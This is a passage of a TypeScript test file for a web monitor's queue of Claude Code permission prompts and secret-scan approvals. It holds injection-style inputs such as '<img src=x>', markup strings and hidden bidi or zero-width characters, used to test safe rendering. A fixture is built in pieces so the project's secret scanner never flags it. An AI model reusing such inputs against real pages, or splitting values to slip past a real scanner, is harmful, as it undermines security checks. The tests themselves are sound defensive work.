    prompt: { asker: { kind: "main" }, calls: [getCall()], isConfirmed: false, confirmedAt: null, ...facts }, ...overrides,
  });
  const renderCard = (item: unknown, props: Record<string, unknown> = {}) => render("SheetBodyQ", { item, draft: {}, onDraft: () => undefined, cliPath: CLI_PATH, ...props });
  // label → its values, a label with several values keeps them in order
  const getRows = (tree: RenderedNode) => {
    const rows: Record<string, string[]> = {};
    let values: string[] = [];
    for (const cell of findNodes(tree, (node) => node.type === "dt" || node.type === "dd")) {
      if (cell.type === "dt") rows[textOf(cell)] = values = [];
      else values.push(textOf(cell));
    }
    return rows;
  };

  test("it names session, agent, call and wait, says whose claim it is and where to answer, in place of the fixed body", () => {
    const tree = renderCard(promptItem());
    assert.deepEqual(getRows(tree), {
      Session: [`${SESSION_ID} glass-atrium`], Agent: ["Main session"], Call: ["Bash git"], Waits: ["Since Nov 13 14:12"], State: ["Not confirmed by Claude Code"],
    });
    const text = textOf(tree);
    assert.deepEqual([text.includes(CLAIM), text.includes(TERMINAL), text.includes("Fixed words of the server.")], [true, true, false], text);
  });

  describe("who waits", () => {
    const rows = [
      { name: "a subagent", asker: { kind: "agent", type: "general-purpose", idTail: "c6e8" }, expected: "general-purpose …c6e8" },
      { name: "an agent without a type", asker: { kind: "agent", type: null, idTail: "c6e8" }, expected: "Agent …c6e8" },
      { name: "only the host told of the prompt", asker: { kind: "unknown" }, expected: "Not reported" },
    ];
    for (const row of rows) test(row.name, () => assert.deepEqual(getRows(renderCard(promptItem({ asker: row.asker }))).Agent, [row.expected]));
  });

  describe("what the call asks for", () => {
    const rows = [
      { name: "a tool that shows its name alone", calls: [getCall({ tool: "Skill", summary: null })], expected: ["Skill"] },
      { name: "a withheld field says so", calls: [getCall({ summary: null, isWithheld: true })], expected: ["Bash withheld"] },
      { name: "no tool reported", calls: [], expected: ["Not reported"] },
      { name: "several calls, each with its time", calls: [getCall(), getCall({ tool: "Write", summary: "/srv/a.txt", reportedAt: "2026-11-13T05:14:00.000Z" })],
        expected: ["Bash git 14:12 Write /srv/a.txt 14:14 Some may already be answered."] },
    ];
    for (const row of rows) test(row.name, () => assert.deepEqual(getRows(renderCard(promptItem({ calls: row.calls }))).Call, row.expected));
  });

  describe("whether the host still shows the wait", () => {
    const confirmedAt = "2026-11-13T05:20:00.000Z";
    const rows = [
      { name: "seen a moment ago", facts: { isConfirmed: true, confirmedAt }, expected: "Claude Code lists this session as waiting" },
      { name: "seen earlier", facts: { isConfirmed: false, confirmedAt }, expected: "Not confirmed by Claude Code, last listed Nov 13 14:20" },
    ];
    for (const row of rows) test(row.name, () => assert.deepEqual(getRows(renderCard(promptItem(row.facts))).State, [row.expected]));
  });

  describe("a prompt that is over keeps the claim and drops the wait, the state and the way to answer", () => {
    const open = promptItem({ isConfirmed: true, confirmedAt: "2026-11-13T05:20:00.000Z" });
    const rows = [
      { name: "opened from the Done part", getTree: () => renderCard({ ...open, status: "seen", closedAt: "2026-11-13T05:30:00.000Z" }, { isDone: true }) },
      { name: "closed while its sheet is open", getTree: () => render("QueueSheetQ", { queue: { ...withList(buildQueue().queue, []), sheet: { kind: "left", id: open.id, item: open, copies: [open] } } }) },
    ];
    for (const row of rows) {
      test(row.name, () => {
        const tree = row.getTree();
        assert.deepEqual([Object.keys(getRows(tree)), textOf(tree).includes(CLAIM), textOf(tree).includes(TERMINAL)], [["Session", "Agent", "Call"], true, false]);
      });
    }
  });

  test("a call's text is drawn as text, a tag in it included", () => {
    const tree = renderCard(promptItem({ calls: [getCall({ tool: "WebFetch", summary: "<img src=x>" })] }));
    assert.deepEqual([getRows(tree).Call, findNodes(tree, (node) => node.type === "img").length], [["WebFetch <img src=x>"], 0]);
  });

  test("nothing on the sheet answers the prompt, removes it or sends it on: its foot closes the item or keeps it for later", () => {
    const item = promptItem({}, { canRemove: true, canSendOn: true });
    const { queue, calls } = buildQueue();
    const foot = render("SheetFootQ", { item, draft: {}, queue, isBusy: false, error: null });
    const controls = [renderCard(item), foot].flatMap((tree) => findNodes(tree, (node) => ["button", "input", "textarea", "select", "a"].includes(String(node.type))));
    assert.deepEqual(controls.map((node) => textOf(node)), ["Mark as read", "Read later"]);
    for (const control of controls) (control.props.onClick as () => void)();
    assert.deepEqual(calls, [["settle", 91, "seen"], ["later", 91]]);
    assert.match(textOf(foot), /Mark as read closes this item\. It answers nothing in the terminal\./);
  });

  describe("nothing on the sheet answers the prompt, whatever the server hands with it", () => {
    const press = { state: "sent", notice: "Deny sent.", card: { tool: "Bash", program: "git", since: "2026-11-13T05:12:00.000Z" } };
    for (const [name, facts] of [["a held call", { heldCall: { id: "5ca1ab1e-0000-4000-8000-000000000091" } }], ["a press on record", { press }]] as const) {
      test(name, () => {
        const item = promptItem(facts);
        const { queue, calls } = buildQueue();
        const foot = render("SheetFootQ", { item, draft: {}, queue, isBusy: false, error: null });
        const controls = [renderCard(item), foot].flatMap((tree) => findNodes(tree, (node) => ["button", "input", "textarea", "select", "a"].includes(String(node.type))));
        assert.deepEqual(controls.map((node) => textOf(node)), ["Mark as read", "Read later"]);
        for (const control of controls) (control.props.onClick as () => void)();
        assert.deepEqual(calls, [["settle", 91, "seen"], ["later", 91]]);
      });
    }
  });

  test("a refused act is said in the foot", () => {
    const foot = render("SheetFootQ", { item: promptItem(), draft: {}, queue: buildQueue().queue, isBusy: false, error: "This item is not open." });
    assert.match(textOf(foot), /This item is not open\./);
  });
});

// the owner judges the hook's own capture → the server's display form drawn as it is, never the line as markup, never cut
describe("the secret-approval card", () => {
  const QUOTE = String.fromCharCode(34);
  const SCAN_PATH = "/Users/owner/Desktop/git/glass-atrium/monitor/src/server/queue/example-config.ts";
  const FAR = "2099-11-27T05:50:00.000Z";
  const REQUEST_ID = "5ca1ab1e-0000-4000-8000-000000000077";
  // the list facts the server hands while its store holds the request (owner-views.ts → getScanApprovalFacts)
  const getHeldFacts = (state: string, expiresAt: string, agentType: string | null = "glass-atrium-dev-front") => ({ state, lineCount: 1, expiresAt, path: SCAN_PATH, rule: "SEC-013", agentType, requestId: REQUEST_ID });
  // harmless parts joined at run time → an assignment the scanner never refuses
  const getLine = (value: string) => ["greeting = ", QUOTE, value, QUOTE, ";"].join("");
  const getRead = (lines: string[], agentType = "glass-atrium-dev-front") => ({
    path: SCAN_PATH, rule: "SEC-013", agentType,
    lines: lines.map((line) => ({ hash: getLineHash(line), ...getLineDisplay(line) })),
  });
  const scanItem = (overrides: Record<string, unknown> = {}) => buildItem({
    id: 77, title: "Secret scan refused: approve one write?", body: SCAN_ITEM_BODY, isApprovalClass: true, recommendedCode: "R2",
    options: [
      { code: "R1", label: "Approve this write once", pros: "", cons: "A real secret in a line gets written to the file." },
      { code: "R2", label: "Decline", pros: "", cons: "" },
    ],
    scanApproval: getHeldFacts("pending", FAR), ...overrides,
  });
  const READY = (lines: string[], agentType?: string) => ({ status: "ready", data: getRead(lines, agentType) });
  const MONITOR_WITHDRAWN = "Withdrawn by the monitor: its request was gone before any answer. Nothing was approved or declined.";
  // the server's view of an item the monitor withdrew: the stored reason, and request facts built without the store
  const monitorWithdrawn = () => scanItem({
    status: "withdrawn", withdrawReason: "monitor_request_gone", closedAt: "2026-11-19T05:30:00.000Z",
    scanApproval: { state: "gone", lineCount: null, expiresAt: null, path: null, rule: null, agentType: null, requestId: null },
  });
  const ownerRemoved = () => ({ ...monitorWithdrawn(), withdrawReason: "owner_removed", ownerWithdrawnAt: "2026-11-19T05:30:00.000Z" });
  const renderCard = (item: unknown, scanRead: unknown = READY([getLine("hello")])) => render("SheetBodyQ", { item, draft: {}, onDraft: () => undefined, cliPath: CLI_PATH, scanRead });
  const plates = (tree: RenderedNode) => byClass(tree, "scan-plate");
  const childrenOf = (node: RenderedNode) => (node.children ?? []).flat(Infinity as 1) as Array<RenderedNode | string>;
  // the host elements as the browser lays them out: component and fragment wrappers unwrapped
  const hostChildren = (node: RenderedNode): RenderedNode[] => childrenOf(node).flatMap((child) => {
    if (typeof child !== "object" || child === null) return [];
    return child.type === "Fragment" || /^[A-Z]/.test(String(child.type)) ? hostChildren(child) : [child];
  });
  // the words as read: collectText joins every node with a space
  const textOf = (node: RenderedNode | string | undefined) => collectText((node ?? null) as RenderedNode).replace(/\s+/g, " ").trim();
  const asSegment = (child: RenderedNode | string) => (typeof child === "string" ? { text: child } : { mark: collectText(child) });
  const optionInputs = (tree: RenderedNode) => findNodes(tree, (node) => node.type === "input" && node.props?.type === "radio");

  describe("a mark segment draws its tile, never the raw character", () => {
    const rows = [
      { name: "C0 control: TAB", cp: 0x09 }, { name: "C1 control", cp: 0x85 }, { name: "soft hyphen", cp: 0xad }, { name: "combining grapheme joiner", cp: 0x34f },
      { name: "Arabic letter mark", cp: 0x61c }, { name: "Hangul filler", cp: 0x115f }, { name: "Khmer inherent vowel", cp: 0x17b4 }, { name: "Mongolian vowel separator", cp: 0x180e },
      { name: "zero-width space", cp: 0x200b }, { name: "bidi override U+202E", cp: 0x202e }, { name: "bidi isolate U+2066", cp: 0x2066 }, { name: "line separator", cp: 0x2028 },
      { name: "no-break space", cp: 0xa0 }, { name: "byte order mark", cp: 0xfeff }, { name: "interlinear annotation", cp: 0xfff9 },
    ];
    for (const row of rows) {
      test(row.name, () => {
        const char = String.fromCodePoint(row.cp);
        const label = `U+${row.cp.toString(16).toUpperCase().padStart(4, "0")}`;
        const [plate] = plates(renderCard(scanItem(), READY([getLine(`a${char}b`)])));
        const texts = childrenOf(plate as RenderedNode).filter((child): child is string => typeof child === "string");
        const tiles = byClass(plate as RenderedNode, "scan-mark");
        assert.deepEqual(
          { isRawShown: texts.some((text) => text.includes(char)), tiles: tiles.map((tile) => [collectText(tile), tile.props.role, tile.props["aria-label"]]) },
          { isRawShown: false, tiles: [[label, "img", `hidden character ${label}`]] },
        );
      });
    }

    test("a trailing space is a tile at the plate's end", () => {
      const [plate] = plates(renderCard(scanItem(), READY([`${getLine("hello")} `])));
      assert.deepEqual(asSegment(childrenOf(plate as RenderedNode).at(-1)!), { mark: "U+0020" });
    });
  });

  test("each plate's children are the server's segments in order, nothing else", () => {
    const line = getLine(`a${String.fromCodePoint(0x200b)}b${String.fromCodePoint(0x202e)}c`);
    const [plate] = plates(renderCard(scanItem(), READY([line])));
    assert.deepEqual([childrenOf(plate as RenderedNode).map(asSegment), plate!.props.dir], [getPlain(getLineDisplay(line).segments), "ltr"]);
  });

  test("a line holding markup characters is drawn as its text, never as elements", () => {
    const line = getLine("**b** <b>x</b> ## h | a | ``` <a href=x>y</a>");
    const [plate] = plates(renderCard(scanItem(), READY([line])));
    const elements = findNodes(plate as RenderedNode, (node) => typeof node.type === "string" && node !== plate).map((node) => node.type);
    assert.deepEqual([elements, collectText(plate as RenderedNode)], [[], line]);
  });

  test("the literal text U+200B makes no tile, a real U+200B exactly one", () => {
    const tiles = (line: string) => byClass(plates(renderCard(scanItem(), READY([line])))[0] as RenderedNode, "scan-mark").length;
    assert.deepEqual([tiles(getLine("U+200B")), tiles(getLine(`x${String.fromCodePoint(0x200b)}y`))], [0, 1]);
  });

  test("3 captured lines make 3 plates in file order, each led by its own line head with the cue first", () => {
    const lines = [getLine("one"), "const x = process.env.HOME;", "const x = config.field;"];
    const tree = renderCard(scanItem({ scanApproval: { state: "pending", lineCount: 3, expiresAt: FAR } }), READY(lines));
    const blocks = byClass(tree, "scan-line").map((block) => [hostChildren(byClass(block, "scan-line-head")[0] as RenderedNode).map(textOf), collectText(plates(block)[0] as RenderedNode)] as const);
    assert.deepEqual(blocks.map(([head, plate]) => [head[0], plate]), [["Literal value", lines[0]], ["Env reference", lines[1]], ["Field reference", lines[2]]]);
    assert.deepEqual(blocks.map(([head]) => head[2]!.split(" · ")[1]), ["1 of 3", "2 of 3", "3 of 3"]);
  });

  test("the line head shows the server's length and classes", () => {
    const line = getLine(`Ab9 ${String.fromCodePoint(0xe9)}${"x".repeat(1200)}`);
    const { value } = getLineDisplay(line);
    const [head] = byClass(renderCard(scanItem(), READY([line])), "scan-line-head");
    assert.deepEqual(childrenOf(head as RenderedNode).map((child) => textOf(child as RenderedNode)), ["⚠ Literal value", `${value.length.toLocaleString("en-US")} characters`, "a–z, A–Z, 0–9, space, non-ASCII"]);
  });

  // one captured line → its head's cue cell is the cue, glyph plus words; no summary sentence above it
  describe("a single captured line draws no cue summary, its head cell the cue", () => {
    const rows = [
      { name: "one literal line", lines: [getLine("hello")], cell: "⚠ Literal value" },
      { name: "one reference line", lines: ["const x = other;"], cell: "Name reference" },
    ];
    for (const row of rows) {
      test(row.name, () => {
        const tree = renderCard(scanItem(), READY(row.lines));
        const [body] = byClass(tree, "queue-sheet-body");
        const parts = hostChildren(body as RenderedNode);
        const titleAt = parts.findIndex((part) => part.type === "h3");
        const [head] = byClass(tree, "scan-line-head");
        assert.deepEqual([byClass(tree, "scan-cue").length, parts[titleAt + 1]?.props.className, textOf(childrenOf(head as RenderedNode)[0] as RenderedNode)], [0, "scan-line", row.cell]);
      });
    }
  });

  describe("the cue summary of several lines is the first part after the title", () => {
    const rows = [
      { name: "some of several lines literal", lines: [getLine("a"), "const x = other;", getLine("b")], expected: "⚠ 2 of 3 lines assign a literal value." },
      { name: "none of several lines literal", lines: ["const x = other;", "const x = config.field;", "const x = process.env.HOME;"], expected: "None of the 3 lines assigns a literal value." },
    ];
    for (const row of rows) {
      test(row.name, () => {
        const [body] = byClass(renderCard(scanItem(), READY(row.lines)), "queue-sheet-body");
        const parts = hostChildren(body as RenderedNode);
        const titleAt = parts.findIndex((part) => part.type === "h3");
        assert.deepEqual([parts[titleAt + 1]?.props.className, textOf(parts[titleAt + 1])], ["scan-cue", row.expected]);
      });
    }
  });

  // [label, value] per row, in the sheet's order
  const factRows = (tree: RenderedNode) => {
    const cells = byClass(tree, "scan-facts").flatMap((list) => findNodes(list, (node) => node.type === "dt" || node.type === "dd").map((node) => textOf(node)));
    return cells.flatMap((cell, index) => (index % 2 === 0 ? [[cell, cells[index + 1]]] : []));
  };

  test("the facts carry the full path, the whole session id, the rule, the agent and the request id, none cut", () => {
    const facts = (agentType: string) => Object.fromEntries(factRows(renderCard(scanItem(), READY([getLine("hello")], agentType))));
    const shown = facts("glass-atrium-dev-front");
    assert.deepEqual(shown, {
      File: SCAN_PATH, Rule: "SEC-013 credential assignment", Session: `${SESSION_ID} glass-atrium`, Agent: "glass-atrium-dev-front", Request: REQUEST_ID,
      Approval: "Once, within 10 minutes of your yes", Waits: `Until ${call<string>("getEndTimeQ", FAR)}`,
    });
    assert.deepEqual([Object.values(shown).some((value) => String(value).includes("…")), facts("").Agent], [false, "Main session"]);
  });

  // the id tells two sessions apart, a name can repeat → the whole id leads as the row's machine string, the name after it
  test("the Session fact draws the whole session id first, then the session name", () => {
    const cells = findNodes(byClass(renderCard(scanItem()), "scan-facts")[0] as RenderedNode, (node) => node.type === "dt" || node.type === "dd");
    const session = cells[cells.findIndex((cell) => textOf(cell) === "Session") + 1] as RenderedNode;
    const [first, second] = hostChildren(session);
    assert.deepEqual([first?.props.atom, textOf(first), textOf(second)], ["MachineString", SESSION_ID, "glass-atrium"]);
  });

  // the scan read answers only while the request waits → the list facts carry what an approval binds; a gone request carries none
  describe("without the scan read the facts come from the list while the store holds the request", () => {
    const UNTIL = "2099-11-26T06:04:00.000Z";
    const approved = (facts: unknown) => scanItem({ status: "answered", answeredAt: "2026-11-26T05:54:00.000Z", answer: { code: "R1", text: null }, scanApproval: facts });
    const session = ["Session", `${SESSION_ID} glass-atrium`];
    const rows = [
      {
        name: "approved, window open", item: approved(getHeldFacts("approved", UNTIL)),
        expected: [["File", SCAN_PATH], ["Rule", "SEC-013 credential assignment"], session, ["Agent", "glass-atrium-dev-front"], ["Request", REQUEST_ID], ["Approval", "Once, until 15:04"]],
      },
      {
        name: "approved for the main session", item: approved(getHeldFacts("approved", UNTIL, null)),
        expected: [["File", SCAN_PATH], ["Rule", "SEC-013 credential assignment"], session, ["Agent", "Main session"], ["Request", REQUEST_ID], ["Approval", "Once, until 15:04"]],
      },
      {
        name: "pending, the lines still reading", item: scanItem(), read: { status: "loading", data: null },
        expected: [["File", SCAN_PATH], ["Rule", "SEC-013 credential assignment"], session, ["Agent", "glass-atrium-dev-front"], ["Request", REQUEST_ID], ["Approval", "Once, within 10 minutes of your yes"], ["Waits", `Until ${call<string>("getEndTimeQ", FAR)}`]],
      },
      {
        name: "approved, then gone", item: approved({ state: "gone", lineCount: null, expiresAt: null, path: null, rule: null, agentType: null, requestId: null }),
        expected: [],
      },
    ];
    for (const row of rows) test(row.name, () => assert.deepEqual(factRows(renderCard(row.item, row.read ?? { status: "loading", data: null })), row.expected));
  });

  describe("the sheet's own scan read", () => {
    // one mount of the hook with its effects run and the reply settled
    const runRead = async (item: unknown, status: number) => {
      const paths: string[] = [];
      let reloads = 0;
      const stateful = createStatefulReact();
      const page = (await loadScreenModule(QUEUE_SRC, {
        React: stateful.react, URLSearchParams, window: { UI: uiStub(), location: { hash: "#queue" } },
        fetch: async (path: string) => { paths.push(path); return { status, json: async () => (status === 200 ? getRead([getLine("hello")]) : { error: "secret_request_gone" }) }; },
      })) as ScreenModule;
      stateful.resetCursor();
      (page.useScanReadQ as (item: unknown, onGone: () => void) => unknown)(item, () => { reloads += 1; });
      stateful.flushEffects();
      await new Promise((resolve) => setImmediate(resolve));
      return { paths, reloads };
    };

    test("after the yes no request reaches the scan read route", async () => {
      const item = scanItem({ status: "answered", answeredAt: "2026-11-26T05:54:00.000Z", answer: { code: "R1", text: null }, scanApproval: getHeldFacts("approved", FAR) });
      assert.deepEqual(await runRead(item, 409), { paths: [], reloads: 0 });
    });

    // the list still read pending → a 409 means the store dropped it: the list's next read shows that state at once
    const rows = [
      { name: "a 409 re-reads the list at once", status: 409, reloads: 1 },
      { name: "the lines on screen re-read nothing", status: 200, reloads: 0 },
      { name: "an outage re-reads nothing", status: 503, reloads: 0 },
    ];
    for (const row of rows) {
      test(row.name, async () => assert.deepEqual(await runRead(scanItem(), row.status), { paths: ["/api/queue/owner/items/77/scan-approval"], reloads: row.reloads }));
    }
  });

  test("the warning line stands directly above the options and the item body is not drawn", () => {
    const [body] = byClass(renderCard(scanItem()), "queue-sheet-body");
    const parts = hostChildren(body as RenderedNode);
    const optionsAt = parts.findIndex((part) => part.type === "fieldset");
    assert.equal(textOf(parts[optionsAt - 1]), "⚠ If any line holds a real password or key, decline.");
    assert.equal(collectText(body as RenderedNode).includes(SCAN_ITEM_BODY), false);
  });

  describe("Approve stays closed until the captured lines are on screen; Decline stays open", () => {
    const past = "2020-01-01T00:00:00.000Z";
    const rows = [
      { name: "reading the capture", item: scanItem(), read: { status: "loading", data: null }, expected: [true, false] },
      { name: "the read failed", item: scanItem(), read: { status: "failed", data: null }, expected: [true, false] },
      { name: "the request expired", item: scanItem({ scanApproval: { state: "pending", lineCount: 1, expiresAt: past } }), read: { status: "loading", data: null }, expected: [true, false] },
      { name: "the request is gone", item: scanItem({ scanApproval: { state: "gone", lineCount: null, expiresAt: null } }), read: { status: "loading", data: null }, expected: [true, false] },
      { name: "the lines are on screen", item: scanItem(), read: READY([getLine("hello")]), expected: [false, false] },
    ];
    for (const row of rows) test(row.name, () => assert.deepEqual(optionInputs(renderCard(row.item, row.read)).map((input) => Boolean(input.props.disabled)), row.expected));

    test("a closed Approve says why under it, an open one says nothing", () => {
      const reasons = (read: unknown) => byClass(renderCard(scanItem(), read), "queue-option-reason").map((node) => textOf(node));
      assert.deepEqual([reasons({ status: "loading", data: null }), reasons(READY([getLine("hello")]))], [["Needs the captured lines on screen."], []]);
    });

  });

  describe("each state says its words in the lines' place", () => {
    const answered = (code: string, state: string, expiresAt: string | null) => scanItem({ status: "answered", answeredAt: "2026-11-26T05:54:00.000Z", answer: { code, text: null }, scanApproval: { state, lineCount: 1, expiresAt } });
    const rows = [
      { name: "reading the capture", item: scanItem(), read: { status: "loading", data: null }, expected: "Reading the captured lines…" },
      { name: "the read failed", item: scanItem(), read: { status: "failed", data: null }, expected: "⚠ The captured lines could not be read. Retry" },
      { name: "approved, window open", item: answered("R1", "approved", FAR), expected: "✓ Approved 14:54 · line dropped, hash kept" },
      { name: "approved, request gone", item: answered("R1", "gone", null), expected: "Ended: used, expired or lost in a monitor restart." },
      { name: "approved, window over", item: answered("R1", "approved", "2020-01-01T00:00:00.000Z"), expected: "Ended: used, expired or lost in a monitor restart." },
      { name: "declined", item: answered("R2", "gone", null), expected: "Declined 14:54 · line dropped, nothing written" },
      { name: "withdrawn", item: scanItem({ status: "withdrawn", scanApproval: { state: "gone", lineCount: null, expiresAt: null } }), expected: "Withdrawn by the session · line dropped" },
      { name: "withdrawn by the monitor", item: monitorWithdrawn(), expected: MONITOR_WITHDRAWN },
      { name: "removed by the owner", item: ownerRemoved(), expected: "Removed by you · request dropped" },
      { name: "pending expired", item: scanItem({ scanApproval: { state: "pending", lineCount: 1, expiresAt: "2020-01-01T00:00:00.000Z" } }), expected: "Expired: no answer in 24 h · line dropped" },
      { name: "gone after a monitor restart", item: scanItem({ scanApproval: { state: "gone", lineCount: null, expiresAt: null } }), expected: "Gone: monitor restarted · session must ask again" },
    ];
    for (const row of rows) {
      test(row.name, () => {
        const tree = renderCard(row.item, row.read ?? READY([getLine("hello")]));
        assert.deepEqual([textOf(byClass(tree, "scan-state")[0]), plates(tree).length], [row.expected, 0]);
      });
    }
  });

  test("an approval reads its server end time and turns ended one second past it", () => {
    const item = scanItem({ status: "answered", answeredAt: "2026-11-26T05:54:00.000Z", answer: { code: "R1", text: null }, scanApproval: { state: "approved", lineCount: 1, expiresAt: "2099-11-26T06:04:00.000Z" } });
    const [approval] = findNodes(renderCard(item), (node) => node.type === "dd" && collectText(node).startsWith("Once"));
    const end = Date.parse("2099-11-26T06:04:00.000Z");
    assert.deepEqual([textOf(approval as RenderedNode), call("getScanStateQ", item, end - 1000), call("getScanStateQ", item, end + 1000)], ["Once, until 15:04", "approved", "ended"]);
  });

  describe("Send answer on a request the server no longer holds", () => {
    const GONE_ANSWER = "Not approved: request gone. Nothing passes.";

    test("says nothing passes, keeps the item open and re-reads the page at once", async () => {
      const page = (await loadScreenModule(QUEUE_SRC, {
        window: { UI: uiStub() },
        fetch: async () => ({ status: 409, json: async () => ({ error: "secret_request_gone" }) }),
      })) as ScreenModule;
      let busy: Busy = new Map();
      let reloads = 0;
      const isDone = await (page.sendActionQ as (deps: unknown) => Promise<boolean>)({
        id: 77, action: "answer", body: { code: "R1" }, setBusy: (next: (prev: Busy) => Busy) => { busy = next(busy); }, setDrafts: () => undefined, reload: () => { reloads += 1; },
      });
      assert.deepEqual([isDone, getPlain(busy.get(77)), reloads], [false, { isBusy: false, error: GONE_ANSWER }, 1]);
    });

    // the re-read's list facts → the request ended; the owner's pick of Approve was made on lines no longer there
    const rows = [
      { name: "gone", facts: { state: "gone", lineCount: null, expiresAt: null }, line: "Gone: monitor restarted · session must ask again" },
      { name: "expired", facts: { state: "pending", lineCount: 1, expiresAt: "2020-01-01T00:00:00.000Z" }, line: "Expired: no answer in 24 h · line dropped" },
    ];
    for (const row of rows) {
      test(`after the re-read reads ${row.name}: its line, no plate, Approve closed and unpicked, Send answer quiet, the alert kept`, () => {
        const { queue } = buildQueue({ drafts: { 77: { code: "R1" } }, busy: getRefusedBusy(77, GONE_ANSWER) });
        const tree = renderSheet({ item: scanItem({ scanApproval: row.facts }), queue });
        const [approve] = optionInputs(tree);
        const [send] = buttonLabelled(tree, "Send answer");
        assert.deepEqual({
          line: textOf(byClass(tree, "scan-state")[0]), plates: plates(tree).length, facts: byClass(tree, "scan-facts").length,
          approve: [approve?.props.disabled, approve?.props.checked], isSendInk: String(send?.props.className).split(" ").includes("primary"),
          alerts: findNodes(tree, (node) => node.type === "p" && node.props?.role === "alert").map((node) => textOf(node)),
        }, { line: row.line, plates: 0, facts: 0, approve: [true, false], isSendInk: false, alerts: [`✕ ${GONE_ANSWER}`] });
      });
    }
  });

  // an ended request's tag word stands in for Approval where the list leaves the fact cell out
  describe("the list row carries facts, never the line", () => {
    const row = (item: unknown, isDone = false) => {
      const cells = call<{ tags: Array<{ text: string; narrowText?: string }>; fact: string | null }>("getRowCellsQ", { item, copies: [item], isDone }, false);
      return [cells.tags.map((tag) => tag.text), cells.fact, cells.tags.flatMap((tag) => (tag.narrowText ? [tag.narrowText] : []))];
    };
    const rows = [
      { name: "one pending line", item: scanItem(), expected: [["Approval"], "1 line", []] },
      { name: "three pending lines", item: scanItem({ scanApproval: { state: "pending", lineCount: 3, expiresAt: FAR } }), expected: [["Approval"], "3 lines", []] },
      { name: "an expired request", item: scanItem({ scanApproval: { state: "pending", lineCount: 1, expiresAt: "2020-01-01T00:00:00.000Z" } }), expected: [["Approval"], "Expired", ["Expired"]] },
      { name: "a gone request", item: scanItem({ scanApproval: { state: "gone", lineCount: null, expiresAt: null } }), expected: [["Approval"], "Gone", ["Gone"]] },
      { name: "done, approved", item: scanItem({ status: "delivered", answeredAt: FAR, answer: { code: "R1", text: null } }), isDone: true, expected: [["Approved"], "Decision", []] },
      { name: "done, declined", item: scanItem({ status: "delivered", answeredAt: FAR, answer: { code: "R2", text: null } }), isDone: true, expected: [["Declined"], "Decision", []] },
      { name: "done, withdrawn", item: scanItem({ status: "withdrawn" }), isDone: true, expected: [["Withdrawn"], "Decision", []] },
    ];
    for (const entry of rows) test(entry.name, () => assert.deepEqual(row(entry.item, entry.isDone), entry.expected));
  });

  // design.md §5.3 / §12.8: who withdrew it is written out, never left to a hover; the fixed words stay on the sheet's end line
  test("a monitor-withdrawn approval's Done row reads Withdrawn, its foot line and name say the monitor withdrew it, no hover carries it, and no request fact shows", () => {
    const item = monitorWithdrawn();
    const tree = render("QueueRowQ", { row: { id: item.id, item, copies: [item], isDone: true }, isSelected: false, cols: ["tag", "fact"], view: { isNameShown: true, isAccountShown: false, tabStopId: item.id }, onSelect: () => undefined, onOrder: () => undefined });
    const [tag] = byClass(tree, "queue-row-tag");
    const [foot] = findNodes(render("EndLineQ", { item }), (node) => node.type === "p");
    assert.deepEqual(
      [textOf(tag), byClass(tag as RenderedNode, "queue-row-kind")[0]?.props.title, textOf(foot), foot?.props.title, byClass(renderCard(item), "scan-facts").length],
      ["Withdrawn", undefined, `Withdrawn by the monitor · ${call<string>("getEndTimeQ", "2026-11-19T05:30:00.000Z")}`, undefined, 0],
    );
    const [row] = findNodes(tree, (node) => node.props?.role === "option");
    assert.match(String(row?.props["aria-label"]), /, Withdrawn by the monitor, ended /);
    assert.equal(call("getScanEndLineQ", "withdrawn_by_monitor", ""), MONITOR_WITHDRAWN);
  });

  test("a removed approval's Done row says the owner removed it, never the monitor", () => {
    assert.deepEqual(call("getEndQ", ownerRemoved()), { text: "Removed", word: "Removed by you" });
  });

  test("the sheet reads the captured lines once, from the owner read route, only while the request is pending", async () => {
    const paths: string[] = [];
    const read = getRead([getLine("hello")]);
    const page = (await loadScreenModule(QUEUE_SRC, {
      URLSearchParams, window: { UI: uiStub(), location: { hash: "#queue" } },
      fetch: async (path: string) => { paths.push(path); return { status: 200, json: async () => read }; },
    })) as ScreenModule;
    const answer = getPlain(await (page.readScanLinesQ as (id: number) => Promise<unknown>)(77));
    assert.deepEqual([paths, answer], [["/api/queue/owner/items/77/scan-approval"], { status: "ready", data: read }]);
  });
});

describe("a session's text and PDF files on its item", () => {
  const attachment = (id: string, type: string, name: string, uploader = "session") => ({ id, name, type, bytes: 2048, width: 0, height: 0, uploader });
  const shot = { ...attachment("11111111-1111-4111-8111-111111111111", "png", "shot.png"), width: 3, height: 2 };
  const notes = attachment("22222222-2222-4222-8222-222222222222", "text", "notes.md");
  const plan = attachment("33333333-3333-4333-8333-333333333333", "pdf", "plan.pdf");
  const item = { id: 9001, kind: "report", attachments: [shot, notes, plan] };

  test("images and files split apart, and the row's title counts each", () => {
    assert.deepEqual(
      [call<Array<{ id: string }>>("getUploaderImagesQ", item, "session").map((image) => image.id), call<Array<{ id: string }>>("getSessionFilesQ", item).map((file) => file.id)],
      [[shot.id], [notes.id, plan.id]],
    );
    const rows = [
      { attachments: [shot], word: "1 image" },
      { attachments: [notes], word: "1 file" },
      { attachments: [shot, shot, notes, plan], word: "2 images, 2 files" },
      { attachments: [], word: false },
    ];
    for (const row of rows) assert.equal(call("getImagesWordQ", { attachments: row.attachments }), row.word, String(row.word));
  });

  test("a text file shows at most its first 20000 characters, never half a surrogate pair", () => {
    const short = "a".repeat(20000);
    const long = `${"a".repeat(19999)}😀tail`;
    assert.deepEqual(call("getShownTextQ", short), { text: short, isCut: false });
    assert.deepEqual(call("getShownTextQ", long), { text: "a".repeat(19999), isCut: true });
    assert.equal(call("getFileCutLineQ"), "Showing the first 20,000 characters; download the file for the rest.");
  });

  test("each file is a row with its name, kind, size and a download link; only a text file reads its text, and nothing is embedded", () => {
    const tree = render("SessionFilesQ", { item });
    const links = findNodes(tree, (node) => node.type === "a");
    assert.deepEqual(
      links.map((node) => [node.props.href, node.props.download, node.props["aria-label"]]),
      [
        [`/api/queue/owner/images/${notes.id}?download=1`, true, "Download notes.md"],
        [`/api/queue/owner/images/${plan.id}?download=1`, true, "Download plan.pdf"],
      ],
    );
    assert.deepEqual(byClass(tree, "queue-file-size").map((node) => collectText(node).trim()), ["· text · 2 KB", "· PDF · 2 KB"]);
    assert.equal(findNodes(tree, (node) => ["iframe", "object", "embed", "img"].includes(node.type)).length, 0);
    assert.deepEqual(findNodes(tree, (node) => node.type === "FileTextQ").map((node) => node.props.id), [notes.id]);
    assert.equal(findNodes(render("SessionFilesQ", { item: { ...item, attachments: [shot] } }), (node) => node.type === "li").length, 0);
  });
});

// the server's flags decide which act the page offers; the page asks first and shows the server's own refusal
describe("removing an item and sending its answer on", () => {
